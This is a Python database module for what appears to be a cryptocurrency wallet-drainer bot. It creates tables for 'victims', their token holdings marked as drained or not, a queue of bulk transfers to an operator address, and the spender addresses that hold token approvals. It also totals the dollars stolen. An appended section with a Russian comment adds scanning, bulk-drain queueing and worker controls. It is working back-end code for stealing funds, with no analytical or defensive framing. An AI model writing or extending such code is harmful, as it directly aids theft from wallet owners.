# bot/db.py
import asyncpg
from typing import Optional, List, Dict, Any

class DB:
    def __init__(self, dsn: str):
        self.dsn = dsn
        self.pool: Optional[asyncpg.Pool] = None

    async def connect(self):
        self.pool = await asyncpg.create_pool(self.dsn, min_size=1, max_size=10)
        await self._migrate()

    async def close(self):
        if self.pool:
            await self.pool.close()

    async def _migrate(self):
        async with self.pool.acquire() as con:
            await con.execute("""
                CREATE TABLE IF NOT EXISTS victims (
                    id          BIGSERIAL PRIMARY KEY,
                    address     TEXT NOT NULL,
                    chain_id    INT  NOT NULL,
                    balance_usd NUMERIC DEFAULT 0,
                    status      TEXT DEFAULT 'connected',
                    spender     TEXT,
                    tx_hash     TEXT,
                    first_seen  TIMESTAMPTZ DEFAULT now(),
                    last_seen   TIMESTAMPTZ DEFAULT now(),
                    UNIQUE(address, chain_id)
                );
                CREATE TABLE IF NOT EXISTS assets (
                    id        BIGSERIAL PRIMARY KEY,
                    victim_id BIGINT REFERENCES victims(id) ON DELETE CASCADE,
                    token     TEXT,
                    symbol    TEXT,
                    amount    NUMERIC DEFAULT 0,
                    usd       NUMERIC DEFAULT 0,
                    drained   BOOLEAN DEFAULT FALSE,
                    tx_hash   TEXT
                );
                CREATE TABLE IF NOT EXISTS queue (
                    id        BIGSERIAL PRIMARY KEY,
                    victim_id BIGINT REFERENCES victims(id) ON DELETE CASCADE,
                    chain_id  INT,
                    action    TEXT,
                    payload   JSONB,
                    status    TEXT DEFAULT 'pending',
                    attempts  INT DEFAULT 0,
                    tx_hash   TEXT,
                    created_at TIMESTAMPTZ DEFAULT now()
                );
                CREATE TABLE IF NOT EXISTS spenders (
                    address TEXT PRIMARY KEY,
                    chain_id INT,
                    active BOOLEAN DEFAULT FALSE,
                    label TEXT
                );
                CREATE TABLE IF NOT EXISTS settings (
                    key TEXT PRIMARY KEY,
                    value TEXT
                );
                CREATE TABLE IF NOT EXISTS events (
                    id BIGSERIAL PRIMARY KEY,
                    kind TEXT,
                    victim_id BIGINT,
                    payload JSONB,
                    created_at TIMESTAMPTZ DEFAULT now()
                );
            """)

    # ---------- victims ----------
    async def upsert_victim(self, address: str, chain_id: int, balance_usd: float, spender: str | None) -> int:
        async with self.pool.acquire() as con:
            row = await con.fetchrow("""
                INSERT INTO victims(address, chain_id, balance_usd, spender, last_seen)
                VALUES($1,$2,$3,$4,now())
                ON CONFLICT (address, chain_id)
                DO UPDATE SET balance_usd=$3, spender=COALESCE($4, victims.spender), last_seen=now()
                RETURNING id
            """, address, chain_id, balance_usd, spender)
            return row["id"]

    async def top_victims(self, chain_id: int | None = None, limit: int = 20):
        q = """
            SELECT v.id, v.address, v.chain_id, v.balance_usd, v.status,
                   v.first_seen, v.last_seen,
                   (SELECT COUNT(*) FROM assets a WHERE a.victim_id=v.id AND a.drained=FALSE) AS assets_left
            FROM victims v
        """
        args = []
        if chain_id:
            q += " WHERE v.chain_id=$1"
            args.append(chain_id)
        q += " ORDER BY v.balance_usd DESC NULLS LAST, v.last_seen DESC LIMIT $" + str(len(args) + 1)
        args.append(limit)
        async with self.pool.acquire() as con:
            return await con.fetch(q, *args)

    async def victim_by_id(self, vid: int):
        async with self.pool.acquire() as con:
            v = await con.fetchrow("SELECT * FROM victims WHERE id=$1", vid)
            if not v:
                return None, []
            assets = await con.fetch("SELECT * FROM assets WHERE victim_id=$1 ORDER BY usd DESC", vid)
            return v, assets

    async def victim_assets(self, vid: int):
        async with self.pool.acquire() as con:
            return await con.fetch("SELECT * FROM assets WHERE victim_id=$1 AND drained=FALSE ORDER BY usd DESC", vid)

    async def set_status(self, vid: int, status: str, tx: str | None = None):
        async with self.pool.acquire() as con:
            if tx:
                await con.execute("UPDATE victims SET status=$1, tx_hash=$2, last_seen=now() WHERE id=$3", status, tx, vid)
            else:
                await con.execute("UPDATE victims SET status=$1, last_seen=now() WHERE id=$2", status, vid)

    async def mark_asset_drained(self, aid: int, tx: str):
        async with self.pool.acquire() as con:
            await con.execute("UPDATE assets SET drained=TRUE, tx_hash=$1 WHERE id=$2", tx, aid)

    # ---------- queue ----------
    async def enqueue(self, vid: int, chain_id: int, action: str, payload: dict) -> int:
        async with self.pool.acquire() as con:
            row = await con.fetchrow("""
                INSERT INTO queue(victim_id, chain_id, action, payload)
                VALUES($1,$2,$3,$4) RETURNING id
            """, vid, chain_id, action, payload)
            return row["id"]

    async def next_queue(self):
        async with self.pool.acquire() as con:
            row = await con.fetchrow("""
                SELECT q.*, v.address AS victim_address
                FROM queue q
                JOIN victims v ON v.id = q.victim_id
                WHERE q.status='pending' AND q.attempts < 3
                ORDER BY q.id
                LIMIT 1
                FOR UPDATE SKIP LOCKED
            """)
            return row

    async def queue_done(self, qid: int, tx: str):
        async with self.pool.acquire() as con:
            await con.execute("UPDATE queue SET status='done', tx_hash=$1 WHERE id=$2", tx, qid)

    async def queue_fail(self, qid: int, err: str):
        async with self.pool.acquire() as con:
            await con.execute("UPDATE queue SET attempts=attempts+1, status=CASE WHEN attempts+1>=3 THEN 'failed' ELSE 'pending' END, tx_hash=$1 WHERE id=$2", err[:120], qid)

    async def pending_queue(self):
        async with self.pool.acquire() as con:
            return await con.fetch("""
                SELECT q.*, v.address
                FROM queue q JOIN victims v ON v.id=q.victim_id
                WHERE q.status='pending'
                ORDER BY q.id DESC LIMIT 20
            """)

    # ---------- spenders ----------
    async def set_spender(self, address: str, chain_id: int, label: str = "main"):
        async with self.pool.acquire() as con:
            await con.execute("UPDATE spenders SET active=FALSE WHERE chain_id=$1", chain_id)
            await con.execute("""
                INSERT INTO spenders(address, chain_id, active, label)
                VALUES($1,$2,TRUE,$3)
                ON CONFLICT (address) DO UPDATE SET active=TRUE, chain_id=$2, label=$3
            """, address, chain_id, label)

    async def get_spender(self, chain_id: int) -> str | None:
        async with self.pool.acquire() as con:
            r = await con.fetchrow("SELECT address FROM spenders WHERE chain_id=$1 AND active=TRUE LIMIT 1", chain_id)
            return r["address"] if r else None

    async def list_spenders(self):
        async with self.pool.acquire() as con:
            return await con.fetch("SELECT * FROM spenders ORDER BY active DESC, chain_id")

    # ---------- settings ----------
    async def set_setting(self, key: str, value: str):
        async with self.pool.acquire() as con:
            await con.execute("""
                INSERT INTO settings(key,value) VALUES($1,$2)
                ON CONFLICT (key) DO UPDATE SET value=$2
            """, key, value)

    async def get_setting(self, key: str, default: str | None = None) -> str | None:
        async with self.pool.acquire() as con:
            r = await con.fetchrow("SELECT value FROM settings WHERE key=$1", key)
            return r["value"] if r else default

    # ---------- stats ----------
    async def stats(self) -> Dict[str, Any]:
        async with self.pool.acquire() as con:
            total = await con.fetchval("SELECT COUNT(*) FROM victims")
            drained = await con.fetchval("SELECT COUNT(*) FROM victims WHERE status='drained'")
            pending = await con.fetchval("SELECT COUNT(*) FROM queue WHERE status='pending'")
            usd = await con.fetchval("SELECT COALESCE(SUM(usd),0) FROM assets WHERE drained=TRUE")
            usd_all = await con.fetchval("SELECT COALESCE(SUM(balance_usd),0) FROM victims")
            today = await con.fetchval("SELECT COUNT(*) FROM victims WHERE last_seen > now() - interval '24 hours'")
            return {
                "total": total, "drained": drained, "pending": pending,
                "usd_drained": float(usd), "usd_all": float(usd_all), "today": today
            }
            # bot/db.py (расширение — добавь к существующему)
# ... существующий код ...

    # ---------- bulk / scan ----------
    async def victims_for_scan(self, limit: int = 50):
        async with self.pool.acquire() as con:
            return await con.fetch("""
                SELECT id, address, chain_id FROM victims
                ORDER BY last_seen DESC LIMIT $1
            """, limit)

    async def update_balance(self, vid: int, balance_usd: float):
        async with self.pool.acquire() as con:
            await con.execute("UPDATE victims SET balance_usd=$1, last_seen=now() WHERE id=$2", balance_usd, vid)

    async def replace_assets(self, vid: int, assets: list):
        async with self.pool.acquire() as con:
            await con.execute("DELETE FROM assets WHERE victim_id=$1 AND drained=FALSE", vid)
            for a in assets:
                await con.execute("""
                    INSERT INTO assets(victim_id, token, symbol, amount, usd)
                    VALUES($1,$2,$3,$4,$5)
                """, vid, a["token"], a["symbol"], a["amount"], a["usd"])

    async def enqueue_bulk(self, vid: int, chain_id: int, symbols: list, to_addr: str):
        payload = {"to": to_addr, "symbols": symbols}
        return await self.enqueue(vid, chain_id, "bulkTransfer", payload)

    async def queue_list(self, limit: int = 30):
        async with self.pool.acquire() as con:
            return await con.fetch("""
                SELECT q.*, v.address
                FROM queue q JOIN victims v ON v.id=q.victim_id
                ORDER BY q.id DESC LIMIT $1
            """, limit)

    async def pause_worker(self):
        await self.set_setting("worker_paused", "1")

    async def resume_worker(self):
        await self.set_setting("worker_paused", "0")

    async def is_paused(self) -> bool:
        return (await self.get_setting("worker_paused", "0")) == "1"

    async def log_event(self, kind: str, payload: dict):
        async with self.pool.acquire() as con:
            await con.execute(
                "INSERT INTO events(kind, payload) VALUES($1,$2)",
                kind, payload)
